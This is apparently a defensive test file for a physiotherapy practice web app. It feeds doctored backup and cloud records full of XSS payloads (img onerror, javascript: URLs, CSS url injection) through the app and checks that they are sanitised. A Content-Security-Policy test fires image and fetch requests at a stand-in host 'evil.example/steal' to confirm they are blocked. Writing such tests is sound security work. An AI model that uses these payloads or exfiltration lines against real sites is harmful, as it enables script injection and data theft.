// Data from the cloud, from backup files and from links is treated as untrusted (SEC-2): nothing in it can run as
// script or break a screen, and odd records are tidied or left out before they are used.
const { test, after } = require('node:test');
const assert = require('node:assert/strict');
const { openApp, signUp, fakeServer, closeBrowser } = require('./helpers');

after(closeBrowser);

const XSS = '<img src=x onerror="window.__xss=(window.__xss||0)+1">';
// records as a hijacked account or a doctored backup could hold them
const BAD = {
  settings: { currency: XSS, therapist: XSS, docName: { a: 1 }, startHour: 'abc', endHour: -4, weekStart: 'x', clock: XSS, theme: XSS, sig: 'javascript:alert(1)', goal: '50', reminder: 'Hi {name} ' + XSS, invNext: XSS },
  clients: [
    { id: 'c1', name: 'Maya ' + XSS, phone: XSS, condition: XSS, dob: XSS, createdAt: 12, consent: { at: XSS, sig: 'https://evil.example/x.png" onerror="window.__xss=1', text: XSS },
      plan: { diag: XSS, start: XSS, total: XSS, goals: [{ id: '"><b>', t: XSS, done: 'yes' }, 'junk'], flags: [XSS, 3] }, planHistory: ['junk', { diag: XSS, status: 'discharged', dischargedAt: XSS, summary: XSS }],
      program: { token: '"><img src=x onerror=window.__xss=1>', freq: XSS, note: XSS, at: XSS, items: [{ n: '"><b>', name: XSS, dose: XSS }, { name: 5 }, null] },
      map: { 'f-knee-r': 2, '"><b>': 3, 'f-hip-l': '3;x' }, packages: [{ id: 'pk1', name: XSS, sessions: XSS, price: XSS, bought: XSS }, { name: 'no id' }] },
    { id: 'c2' },                                         // no name
    { id: 'c3', name: { toString: 1 } },
    { id: '"><img src=x onerror=window.__xss=1>', name: 'Bad id' },
    { name: 'No id at all' }, null, 'junk', 7,
  ],
  appts: [
    { id: 'a1', clientId: 'c1', serviceId: 's9', placeId: 'own', date: '2026-12-15', time: '10:00', duration: XSS, price: XSS, cut: XSS, cutPct: XSS, status: XSS, paid: 'no', method: XSS, notes: XSS },
    { id: 'a2', clientId: '"><b>', date: XSS, time: XSS, status: 'done', paid: true, price: 30 },
    { id: 'a3', clientId: 'c2', date: 20261215, time: 1000, status: 'scheduled' },
  ],
  services: [{ id: 's9', name: XSS, price: XSS, duration: XSS, color: 'red;background:url(https://evil.example/c)' }, { id: 's8' }],
  places: [{ id: 'own', name: 'Private', own: true, cut: 0, fee: 0 }, { id: 'p9', name: XSS, cut: XSS, fee: XSS }],
  expenses: [{ id: 'e1', date: XSS, amount: XSS, category: XSS, note: XSS }, { id: 'e2', date: '2026-12-01', amount: 20, category: 'Rent' }],
  notes: [{ id: 'n1', clientId: 'c1', date: XSS, text: XSS, pain: XSS }, { id: 'n2', clientId: 'c1', date: '2026-12-01', text: 'ok', pain: 4 }],
  measures: [{ id: 'm1', clientId: 'c1', kind: XSS, name: XSS, value: XSS, date: XSS }, { id: 'm2', clientId: 'c1', kind: 'rom', name: 'Knee flexion', value: 110, date: '2026-12-01' }],
  waitlist: [{ id: 'w1', name: XSS, phone: XSS, pref: XSS, note: XSS, added: XSS }, { id: 'w2' }],
};

// every screen and the sheets that show stored text, with nothing thrown and no script run
async function tour(page, errors) {
  for (const tab of ['today', 'calendar', 'clients', 'client-c1', 'client-c2', 'client-c3', 'money', 'setup', 'library']) {
    await page.evaluate(t => { go(t); render(); }, tab);
    await page.waitForTimeout(250);
  }
  for (const mode of ['week', 'month', 'day']) { await page.evaluate(m => { go('calendar'); UI.calMode = m; UI.calDate = '2026-12-15'; render(); }, mode); await page.waitForTimeout(200); }
  await page.evaluate(() => { UI.moneyMonth = '2026-12'; go('money'); render(); });
  const sheets = [
    () => openModal(apptDetail(S.appts.find(a => a.id === 'a1'))), () => openModal(apptForm(S.appts.find(a => a.id === 'a1'), false), updateSplit),
    () => openModal(clientForm(getClient('c1'))), () => openModal(planForm(getClient('c1'))), () => ACT.consentView({ dataset: { id: 'c1' } }),
    () => ACT.editProg({ dataset: { id: 'c1' } }), () => { openModal(apptForm(newApptDefaults({}), true), mountApptForm); acRender('m'); acRender(''); },
  ];
  for (const f of sheets) {
    await page.evaluate(`(${f})()`);
    await page.waitForTimeout(250);
    await page.evaluate(() => closeModal());
    await page.waitForTimeout(350);
  }
  await page.waitForTimeout(400);
  assert.equal(await page.evaluate(() => window.__xss), undefined, 'no script from the data ran');
  assert.deepEqual(errors, []);
}
async function checkTidy(page) {
  const r = await page.evaluate(() => ({
    ids: S.clients.map(c => c.id).join(), names: S.clients.map(c => typeof c.name).join(), cur: S.settings.currency, sig: S.settings.sig, hours: [S.settings.startHour, S.settings.endHour, S.settings.weekStart, S.settings.clock, S.settings.theme],
    c1: getClient('c1'), a1: S.appts.find(a => a.id === 'a1'), a2: S.appts.find(a => a.id === 'a2'), a3: S.appts.find(a => a.id === 'a3'), s9: S.services.find(s => s.id === 's9'),
    e1: S.expenses.find(e => e.id === 'e1'), n1: S.notes.find(n => n.id === 'n1'), m1: S.measures.find(m => m.id === 'm1'), money: money(5),
  }));
  assert.equal(r.ids, 'c1,c2,c3', 'records without a usable id are left out');
  assert.equal(r.names, 'string,string,string', 'every client has a name that is text');
  assert.doesNotMatch(r.cur + r.money, /[<>"']/, 'no markup in the currency sign');
  assert.equal(r.sig, '', 'a signature that is not a PNG image is dropped');
  assert.deepEqual(r.hours, [8, 20, 1, '12', 'auto']);
  assert.equal(r.c1.consent.sig, '');
  assert.equal(r.c1.program.token, undefined);
  assert.deepEqual(r.c1.program.items.map(x => [x.n, typeof x.name]), [[undefined, 'string'], [undefined, 'string']], 'exercise numbers that are not numbers are dropped, names become text, junk entries go');
  assert.deepEqual(r.c1.map, { 'f-knee-r': 2 });
  assert.equal(r.c1.packages.length, 1);
  assert.equal(typeof r.c1.packages[0].sessions, 'number');
  assert.equal(r.c1.dob, '');
  assert.match(r.c1.plan.goals[0].id, /^[\w.:-]+$/);
  assert.equal(r.c1.planHistory.length, 1);
  assert.deepEqual([typeof r.a1.duration, typeof r.a1.price, r.a1.status, r.a1.paid], ['number', 'number', 'scheduled', true]);
  assert.deepEqual([r.a2.clientId, r.a2.date, r.a2.time], ['', '', '09:00']);
  assert.deepEqual([r.a3.date, r.a3.time], ['', '09:00']);
  assert.match(r.s9.color, /^#[0-9a-f]{6}$/i);
  assert.deepEqual([r.e1.date, typeof r.e1.amount, r.n1.date, r.n1.pain, r.m1.date, typeof r.m1.value], ['', 'number', '', '', '', 'number']);
}

test('a doctored backup file: tidied on the way in, every screen still works, nothing runs', async () => {
  const { page, errors, ctx } = await openApp();
  await page.fill('#o-name', 'Karim');
  await page.click('[data-act=onbStart]:not([data-demo])');
  await page.waitForTimeout(300);
  await page.evaluate(t => restoreFrom(t), JSON.stringify({ app: 'Junctura', data: BAD }));
  await page.waitForTimeout(400);
  await page.click('.modal [data-act=askBtn]');
  await page.waitForTimeout(600);
  await checkTidy(page);
  await tour(page, errors);
  // files that are not a backup at all are refused
  for (const t of ['[]', '{"data":{"clients":"x","appts":[]}}', 'null', '{"clients":[],"appts":{}}']) {
    await page.evaluate(t => restoreFrom(t), t);
    await page.waitForTimeout(150);
    assert.match(await page.textContent('#toast'), /not a Junctura backup/);
  }
  // and it all still loads after a restart
  await page.reload();
  await page.waitForTimeout(600);
  await checkTidy(page);
  assert.deepEqual(errors, []);
  await ctx.close();
});

test('the same records arriving from the cloud: tidied, shown safely, and good records are not touched', async () => {
  const { page, errors, ctx } = await openApp({ cloud: true });
  await signUp(page);
  await page.click('[data-act=onbStart]:not([data-demo])');
  await page.waitForTimeout(300);
  await page.evaluate(() => { S.clients.push({ id: 'cGood', name: 'Rami Aoun', phone: '03 123 456', createdAt: today() }); save(); });
  await page.waitForTimeout(3200);
  // another "device" writes the doctored records into the account
  await page.evaluate(BAD => {
    const s = JSON.parse(localStorage.getItem('fakeServer')), uid = SESSION.user.id;
    const put = (kind, id, data) => { s.t++; const row = { user_id: uid, kind, id, data, deleted: false, updated_at: new Date(1700000000000 + s.t * 1000).toISOString() }; const i = s.records.findIndex(r => r.user_id === uid && r.kind === kind && r.id === id); if (i >= 0) s.records[i] = row; else s.records.push(row); };
    put('settings', 'main', { ...s.records.find(r => r.kind === 'settings').data, ...BAD.settings });
    for (const k of ['clients', 'appts', 'services', 'places', 'expenses', 'notes', 'measures', 'waitlist']) for (const r of BAD[k]) if (r && typeof r === 'object' && r.id != null) put(k, String(r.id), r);
    put('clients', 'cNull', null); put('junk', 'x', { a: 1 }); put('settings', 'other', { currency: 'X' });
    localStorage.setItem('fakeServer', JSON.stringify(s));
  }, BAD);
  await page.evaluate(() => cloudSync());
  await page.waitForTimeout(900);
  assert.equal(await page.evaluate(() => S.clients.map(c => c.id).sort().join()), 'c1,c2,c3,cGood');
  assert.equal(await page.evaluate(() => JSON.stringify(getClient('cGood'))), JSON.stringify({ id: 'cGood', name: 'Rami Aoun', phone: '03 123 456', createdAt: await page.evaluate(() => today()) }), 'a good record is exactly as it was');
  await page.evaluate(() => { S.clients = S.clients.filter(c => c.id !== 'cGood'); });
  await checkTidy(page);
  await tour(page, errors);
  // with the next sync the tidied versions go back up
  await page.evaluate(() => cloudSync());
  await page.waitForTimeout(900);
  const srv = await fakeServer(page);
  assert.doesNotMatch(srv.records.find(r => r.kind === 'settings' && r.id === 'main').data.currency, /[<>]/);
  assert.equal(await page.evaluate(() => CLOUD.state), 'ok');
  assert.deepEqual(errors, []);
  await ctx.close();
});

test('second layer: the page may only talk to its own files and the configured cloud address', async () => {
  const { page, errors, ctx } = await openApp({ cloud: true, init: () => { window.__csp = []; document.addEventListener('securitypolicyviolation', e => window.__csp.push(e.violatedDirective + ' ' + e.blockedURI)); } });
  // ordinary use breaks none of the rules: fonts, figures, signatures, documents, the fake cloud
  await signUp(page);
  await page.click('[data-act=onbStart][data-demo]');
  await page.waitForTimeout(600);
  for (const tab of ['today', 'calendar', 'clients', 'client-demo-c0', 'money', 'setup', 'library']) { await page.evaluate(t => go(t), tab); await page.waitForTimeout(300); }
  await page.evaluate(() => go('client-demo-c0'));
  await page.waitForTimeout(300);
  await page.click('[data-act=invoiceClient]');
  await page.waitForTimeout(1500);
  assert.deepEqual(await page.evaluate(() => window.__csp), [], 'nothing the app does itself is blocked');
  const csp = await page.getAttribute('meta[http-equiv="Content-Security-Policy"]', 'content');
  assert.match(csp, /connect-src 'self' file: https:\/\/x\.supabase\.co;/);
  assert.match(csp, /img-src 'self' file: data: blob:;/);
  assert.match(csp, /object-src 'none'/);
  const blocked = await page.evaluate(() => new Promise(res => {
    const seen = []; document.addEventListener('securitypolicyviolation', e => seen.push(e.violatedDirective.split(' ')[0] + ' ' + e.blockedURI));
    new Image().src = 'https://evil.example/steal.png?d=1';
    fetch('https://evil.example/steal', { method: 'POST', body: 'x' }).catch(() => {});
    setTimeout(() => res(seen.sort()), 500);
  }));
  assert.deepEqual(blocked.map(x => x.replace(/-elem$/, '')), ['connect-src https://evil.example/steal', 'img-src https://evil.example/steal.png?d=1']);
  assert.deepEqual(errors, []);
  await ctx.close();
});

test('a backup whose save counter is absurdly big does not stop uploads (SEC-5)', async () => {
  const { page, errors, ctx } = await openApp({ cloud: true });
  await signUp(page);
  await page.click('[data-act=onbStart]:not([data-demo])');
  await page.waitForTimeout(300);
  await page.evaluate(() => { S.clients.push({ id: 'c0', name: 'Rami Aoun', createdAt: today() }); save(); });
  await page.waitForTimeout(3200);
  // 2**53 (one more no longer changes it) and 1e400 (read as Infinity)
  for (const [n, big] of [['B', '9007199254740992'], ['C', '1e400']]) {
    const file = `{"app":"Junctura","data":{"rev":${big},"clients":[{"id":"c${n}","name":"From the file ${n}"}],"appts":[]}}`;
    await page.evaluate(t => restoreFrom(t), file);
    await page.waitForTimeout(400);
    await page.click('.modal [data-act=askBtn]:has-text("Add to my account")');
    await page.waitForTimeout(3200);
    assert.ok(await page.evaluate(() => Number.isSafeInteger(S.rev) && S.rev < 1e12), 'the counter stays an ordinary number');
    await page.evaluate(n => { S.clients.push({ id: 'cAfter' + n, name: 'Added after ' + n, createdAt: today() }); save(); }, n);
    await page.waitForTimeout(3200);
    await page.evaluate(() => cloudSync());
    await page.waitForTimeout(800);
    const srv = await fakeServer(page);
    const ids = srv.records.filter(r => r.kind === 'clients' && !r.deleted).map(r => r.id);
    assert.ok(ids.includes('c' + n), 'the restored client reached the account');
    assert.ok(ids.includes('cAfter' + n), 'a client added after the restore reached the account');
  }
  // a stored counter that is already too big is set back when the app starts, and the sync downloads first
  await page.evaluate(() => { const d = JSON.parse(localStorage.getItem('physiodesk.v1')); d.rev = 2 ** 53; localStorage.setItem('physiodesk.v1', JSON.stringify(d)); });
  assert.equal(await page.evaluate(() => migrate(JSON.parse(localStorage.getItem('physiodesk.v1'))).rev), 0);
  assert.deepEqual(errors, []);
  await ctx.close();
});
